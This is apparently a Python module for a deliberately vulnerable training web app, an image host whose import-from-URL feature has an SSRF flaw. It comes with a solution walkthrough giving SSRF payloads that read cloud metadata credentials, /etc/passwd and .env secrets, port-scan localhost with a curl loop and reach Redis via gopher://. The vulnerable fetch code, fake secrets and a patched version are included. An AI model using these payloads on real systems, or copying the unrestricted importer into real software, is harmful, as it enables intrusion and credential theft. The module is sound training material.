"""Pixhaven - image hosting with import-from-URL."""

import core
from core import esc, html_resp, json_resp, redirect, now, ago

KEY = "pixhaven"
NAME = "Pixhaven"
PORT = 8304
THEME = "pixhaven"
SERVER = "Apache/2.4.41 (Ubuntu)"
TAGLINE = "image hosting - importer accepts any URL scheme"
COOKIE = "pixhaven_logged_in"

SOLUTION = {
    "title": "The importer restricts nothing about the URL, including which protocol "
             "it speaks - so it will read local files and talk to non-HTTP services.",
    "severity": "critical",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": "https://medium.com/geekculture/ssrf-vulnerability-from-a-developers-"
              "perspective-3d1562f29c7c",
    "accounts": [("hana.suzuki@mailbox.test", "Member (you)")],
    "root_cause":
        "<p>Import-from-URL is a two-line feature: take <code>img</code>, hand it to the "
        "HTTP client, save what comes back. The client happily speaks whatever protocol "
        "the URL names, and nobody restricted the list.</p>"
        "<p>Most write-ups about this bug stop at &quot;fetch an internal HTTP "
        "service&quot;. The scheme is the more interesting half. "
        "<code>file://</code> turns a request-forgery bug into an arbitrary file read on "
        "the web server itself - no network hop involved at all - and <code>gopher://</code> "
        "lets you write raw bytes into any TCP service that tolerates junk before its "
        "protocol starts. The fix people reach for first (block private IP ranges) does "
        "nothing about either.</p>",
    "code":
        "# apps/pixhaven.py  ->  import_image()\n"
        "SCHEMES = (\"http\", \"https\", \"ftp\", \"sftp\", \"gopher\", \"dict\", \"file\")\n"
        "\n"
        "def import_image(url):\n"
        "    f = core.vfetch(url, NET, allow_schemes=SCHEMES)   # no host check either\n"
        "    return {\"stored\": True, \"bytes\": len(f.body), \"preview\": f.body[:4000]}",
    "steps": [
        "Sign in and open <b>Upload &rarr; Import from a link</b>. Paste any public "
        "image URL and watch the request in your proxy: "
        "<code>GET /fetchimage.php?img=&lt;url&gt;</code>, and the response shows a "
        "preview of what the server pulled down. The preview is the gift - it means "
        "anything you can make the server read, you can read.",
        "Establish that it is really server-side and unfiltered: "
        "<code>?img=http://&lt;id&gt;.oast.pingwire.test/x.png</code> lands on Pingwire, "
        "and <code>?img=https://www.google.com</code> comes back as HTML rather than an "
        "image, so there is no content-type check either.",
        "Reach the metadata service: "
        "<code>?img=http://169.254.169.254/latest/meta-data/hostname</code>, then walk "
        "down to <code>iam/security-credentials/pixhaven-web</code>.",
        "Now change protocol instead of destination. "
        "<code>?img=file:///etc/passwd</code> returns the password file - the server "
        "never left the machine. <code>file:///var/www/html/.env</code> is the one that "
        "matters: database credentials, the Stripe live key and the app secret.",
        "Use it as a port scanner. <code>?img=http://127.0.0.1:21</code> answers with an "
        "FTP banner, <code>:22</code> with the OpenSSH version string, "
        "<code>:6379</code> with a Redis error. A refused port comes back instantly with "
        "a connection error, so open and closed are trivially distinguishable.",
        "Finish on <code>gopher://127.0.0.1:6379/_INFO</code>. Gopher lets you put "
        "arbitrary bytes on the wire, which is how this bug class ends in code "
        "execution against an unauthenticated Redis rather than just information "
        "disclosure.",
    ],
    "requests": [
        ("The importer",
         "GET /fetchimage.php?img=https://cdn.jsdelivr.net/pix/sample.jpg HTTP/1.1\n"
         "Host: 127.0.0.1.nip.io:8304\nCookie: pixhaven_logged_in=<session>"),
        ("Cloud metadata",
         "GET /fetchimage.php?img=http://169.254.169.254/latest/meta-data/iam/"
         "security-credentials/pixhaven-web HTTP/1.1\nHost: 127.0.0.1.nip.io:8304"),
        ("Local file read",
         "curl -s 'http://127.0.0.1.nip.io:8304/fetchimage.php?img=file:///etc/passwd'"),
        ("The one that hurts",
         "curl -s 'http://127.0.0.1.nip.io:8304/fetchimage.php?img="
         "file:///var/www/html/.env'"),
        ("Port scan",
         "for p in 21 22 25 3306 6379 8080 9200; do\n"
         "  echo -n \"$p \"; curl -s -m 5 "
         "\"http://127.0.0.1.nip.io:8304/fetchimage.php?img=http://127.0.0.1:$p\" "
         "| head -c 60; echo; done"),
        ("Non-HTTP protocol",
         "curl -s 'http://127.0.0.1.nip.io:8304/fetchimage.php?img="
         "gopher://127.0.0.1:6379/_INFO'"),
    ],
    "impact":
        "<p>Arbitrary file read on the web server, cloud credentials for the role the "
        "web tier runs as, a working port scanner for the internal network, and a byte "
        "channel into an unauthenticated Redis. <code>.env</code> alone gives up the "
        "database password, the live payment key and the session signing secret - which "
        "is every account on the platform.</p>",
    "fix":
        "<p>The patched build allows exactly two schemes, resolves the host and refuses "
        "reserved ranges, requires the response to carry an image content type, and "
        "caps the body size. The scheme allowlist is the part that is easy to forget "
        "and does the most work: it removes <code>file://</code> and "
        "<code>gopher://</code> entirely rather than trying to filter what they can "
        "reach.</p>",
}

CREDS = {
    "Code": "Success", "Type": "AWS-HMAC",
    "AccessKeyId": "ASIAEXAMPLEQ2R7WXKMNV",
    "SecretAccessKey": "Bx4LqN8vZr2TmKd7YpEc0WsHfUa1iOjGn6QtRzXb",
    "Token": "IQoJb3JpZ2luX2VjEDsaCWV1LWNlbnRyYWwtMSJHMEUCIQDp2vKwXn4mLzR",
    "Expiration": "2026-08-18T11:02:44Z",
}

ETC_PASSWD = """root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
mysql:x:110:113:MySQL Server,,,:/nonexistent:/bin/false
redis:x:111:114::/var/lib/redis:/usr/sbin/nologin
deploy:x:1000:1000:deploy,,,:/home/deploy:/bin/bash
"""

DOT_ENV = """APP_NAME=Pixhaven
APP_ENV=production
APP_KEY=base64:6mXqR2v9TzKp4NdLc7YbEs0WfHu1iOjGnQtRzXbAV8=
APP_DEBUG=false
APP_URL=https://pixhaven.io

DB_CONNECTION=mysql
DB_HOST=db-prod.internal
DB_DATABASE=pixhaven
DB_USERNAME=pixhaven_rw
DB_PASSWORD=r9Tm-Kq2Zx7Lp4Vn

REDIS_HOST=127.0.0.1
REDIS_PASSWORD=null

STRIPE_KEY=pk_live_EXAMPLEDONOTUSE
STRIPE_SECRET=sk_live_EXAMPLEDONOTUSE
MAIL_PASSWORD=SG.9kPq2Rm7Xz4TlNv8BdKc
"""

PROC_ENVIRON = ("APACHE_RUN_USER=www-data\x00APACHE_RUN_GROUP=www-data\x00"
                "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin\x00"
                "PIXHAVEN_INTERNAL_TOKEN=pxh_int_4d91c2a7e0b8\x00")

NET = {
    "hosts": {"db-prod.internal": "10.44.1.20",
              "cdn.jsdelivr.net": "151.101.1.229"},
    "files": {
        "/etc/passwd": ETC_PASSWD,
        "/etc/hostname": "pixhaven-web-03\n",
        "/var/www/html/.env": DOT_ENV,
        "/proc/self/environ": PROC_ENVIRON,
        "/etc/hosts": "127.0.0.1 localhost\n10.44.1.20 db-prod.internal\n",
    },
    "services": {
        "169.254.169.254:80": core.aws_imds("pixhaven-web", CREDS, "", {
            "/latest/meta-data/hostname": "pixhaven-web-03.eu-central-1.compute.internal",
            "/latest/meta-data/instance-id": "i-0be27d4c9a1f36085",
            "/latest/meta-data/local-ipv4": "10.44.2.31",
        }),
        "127.0.0.1:21": core.static_service(
            {}, not_found_body="220 (vsFTPd 3.0.5)\r\n530 Please login with USER and PASS."),
        "127.0.0.1:22": core.static_service(
            {}, not_found_body="SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10\r\n"
                               "Protocol mismatch."),
        "127.0.0.1:6379": core.static_service(
            {}, not_found_body="-ERR unknown command 'GET', with args beginning with:\r\n"
                               "# Server\r\nredis_version:7.0.15\r\n"
                               "os:Linux 5.15.0-91-generic x86_64\r\n"
                               "# Keyspace\r\ndb0:keys=48211,expires=1204\r\n"),
        "127.0.0.1:9200": core.static_service({}, not_found_body=(
            '{"name":"pixhaven-search-1","cluster_name":"pixhaven",'
            '"version":{"number":"8.11.3"},"tagline":"You Know, for Search"}')),
        "10.44.1.20:3306": core.static_service(
            {}, not_found_body="J\x00\x00\x00\n8.0.36-0ubuntu0.22.04.1"),
        "151.101.1.229:443": core.image_service(
            "/", miss=(200, "text/html", "<html><body>jsDelivr</body></html>")),
    },
}

SCHEMES = ("http", "https", "ftp", "sftp", "gopher", "dict", "file")


def import_image(url):
    if core.fixed(KEY):
        scheme, host, port, path = core.split_url(url)
        if scheme not in ("http", "https"):
            return {"ok": False, "error": "Only http and https links can be imported."}
        try:
            ip = core.canon_ip(host) or core.resolve(host, NET)
        except core.DNSError:
            return {"ok": False, "error": "That address could not be resolved."}
        if core.is_private(ip):
            return {"ok": False, "error": "That address is not reachable from here."}
        f = core.vfetch(url, NET, timeout=6.0, source=NAME, pin=ip,
                        allow_schemes=("http", "https"))
        if not f.error and not f.ctype.startswith("image/"):
            return {"ok": False, "error": "That link is not an image (%s)." % f.ctype}
    else:
        # shipped build - every scheme the client knows, any host
        f = core.vfetch(url, NET, timeout=6.0, source=NAME, allow_schemes=SCHEMES,
                        headers={"user-agent": "Pixhaven/2.1 (image importer)"})

    if f.error:
        return {"ok": False, "error": f.detail or f.error, "kind": f.error}
    return {"ok": True, "stored": True, "bytes": len(f.body),
            "content_type": f.ctype, "preview": f.body[:4000]}


def seed():
    t = now()
    return {
        "users": {"hana.suzuki@mailbox.test": {
            "id": "u_88214", "name": "Hana Suzuki", "email": "hana.suzuki@mailbox.test",
            "pw": core.PASSWORD, "plan": "Pixhaven Plus", "quota_mb": 4096,
            "used_mb": 1188, "joined": t - 700 * 86400}},
        "albums": [
            ("Kyoto, spring", 84, t - 40 * 86400),
            ("Bikepacking - Jura", 212, t - 12 * 86400),
            ("Studio tests", 19, t - 3 * 86400),
        ],
        "recent": [
            ("maruyama-park-0412.jpg", 2_411_882, t - 3 * 86400),
            ("col-de-la-faucille.jpg", 3_910_112, t - 12 * 86400),
            ("lens-flare-test-8.png", 884_002, t - 3 * 86400),
            ("kamo-river-dusk.jpg", 5_221_760, t - 41 * 86400),
        ],
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


HEAD = """<style>
.px-top{background:#fff;border-bottom:1px solid var(--border);height:62px;display:flex;
 align-items:center;gap:22px;padding:0 26px}
.px-brand{font-weight:800;font-size:21px;color:#f4712c;letter-spacing:-.02em}
.px-hero{background:linear-gradient(135deg,#fff1e6,#ffe7d4);border-radius:22px;
 padding:26px 28px;margin:0 0 20px}
.px-tile{aspect-ratio:4/3;border-radius:14px;background:linear-gradient(135deg,#ffd9bd,#ffb787);
 display:flex;align-items:flex-end;padding:11px;color:#5a3418;font-weight:650;
 font-size:12.5px}
.px-out{background:#2c1d13;color:#ffd9bd;border-radius:14px;padding:14px 16px;
 white-space:pre-wrap;word-break:break-word;font-family:'JetBrains Mono',monospace;
 font-size:12px;max-height:320px;overflow:auto}
.px-quota{height:7px;border-radius:999px;background:#f0dfd1;overflow:hidden}
.px-quota i{display:block;height:100%;background:#f4712c}
</style>"""


def _shell(me, active, title, inner):
    nav = [("/", "Library"), ("/albums", "Albums"), ("/upload", "Upload")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\" style=\"padding:6px 12px;border-radius:999px\">" + l + "</a>"
                    for h, l in nav)
    body = ("<div class=\"px-top\"><span class=\"px-brand\">pixhaven</span>" + links
            + "<div class=\"grow\"></div><div class=\"flex\"><div class=\"avatar\">"
            + esc(core.initials(me["name"])) + "</div>"
            "<a class=\"small\" href=\"/logout\">Sign out</a></div></div>"
            "<div class=\"wrap\">" + inner + "</div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 20px\">"
            "<div class=\"px-brand\" style=\"font-size:32px\">pixhaven</div>"
            "<div class=\"small\">Somewhere to put your pictures</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Email</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Log in</button></form></div></div>"
            "<p class=\"tiny\" style=\"text-align:center\">New here? "
            "<a href=\"/login\">Make an account</a></p></div>")
    return html_resp(core.page(_M, "Log in - " + NAME, body, HEAD))


def handle(req):
    db, p = _db(), req.path

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if _me(req) else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("We could not log you in with those details.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/login"), COOKIE)

    me = _me(req)
    if not me:
        return redirect("/login")

    if p == "/fetchimage.php":
        return json_resp(import_image(req.q("img")))

    if p == "/upload":
        inner = ("<h1>Upload</h1>"
                 "<div class=\"grid g2\">"
                 "<div class=\"card\"><div class=\"card-h\">From your device</div>"
                 "<div class=\"card-b\"><div class=\"empty\" style=\"border:2px dashed "
                 "var(--border);border-radius:18px\">Drop files here</div></div></div>"
                 "<div class=\"card\"><div class=\"card-h\">Import from a link</div>"
                 "<div class=\"card-b\">"
                 "<div class=\"field\"><label>Image URL</label>"
                 "<input class=\"input mono\" id=\"u\" "
                 "placeholder=\"https://example.com/photo.jpg\"></div>"
                 "<button class=\"btn\" onclick=\"pxgo()\">Import</button>"
                 "<div class=\"tiny\" style=\"margin-top:9px\">We fetch the picture for "
                 "you, so it keeps working even if the original disappears.</div>"
                 "</div></div></div>"
                 "<div class=\"card\" id=\"o\" style=\"display:none\">"
                 "<div class=\"card-h\">Import result</div><div class=\"card-b\">"
                 "<div class=\"px-out\" id=\"ob\"></div></div></div>"
                 "<script>function pxgo(){var o=document.getElementById('o'),"
                 "b=document.getElementById('ob');o.style.display='';"
                 "b.textContent='importing...';"
                 "fetch('/fetchimage.php?img='+encodeURIComponent("
                 "document.getElementById('u').value))"
                 ".then(function(r){return r.text()}).then(function(t){b.textContent=t});}"
                 "</script>")
        return _shell(me, "/upload", "Upload", inner)

    if p == "/albums":
        cards = "".join("<div class=\"card\" style=\"overflow:hidden\">"
                        "<div class=\"px-tile\">" + esc(n) + "</div>"
                        "<div class=\"card-b\"><div class=\"small\">" + str(c)
                        + " photos &middot; " + ago(t) + "</div></div></div>"
                        for n, c, t in db["albums"])
        inner = "<h1>Albums</h1><div class=\"grid g3\">" + cards + "</div>"
        return _shell(me, "/albums", "Albums", inner)

    if p == "/":
        pct = int(100 * me["used_mb"] / me["quota_mb"])
        rows = "".join("<tr><td class=\"mono small\">" + esc(n) + "</td>"
                       "<td class=\"small\">" + core.sizeof(s) + "</td>"
                       "<td class=\"small\">" + ago(t) + "</td></tr>"
                       for n, s, t in db["recent"])
        inner = ("<div class=\"px-hero\"><h1 style=\"margin:0 0 4px\">Hello, "
                 + esc(me["name"].split()[0]) + "</h1>"
                 "<div class=\"small\">" + esc(me["plan"]) + " &middot; "
                 + str(me["used_mb"]) + " MB of " + str(me["quota_mb"]) + " MB used</div>"
                 "<div class=\"px-quota\" style=\"margin-top:12px\"><i style=\"width:"
                 + str(pct) + "%\"></i></div></div>"
                 "<div class=\"card\"><div class=\"card-h\">Recently added</div>"
                 "<table>" + rows + "</table></div>")
        return _shell(me, "/", "Library", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
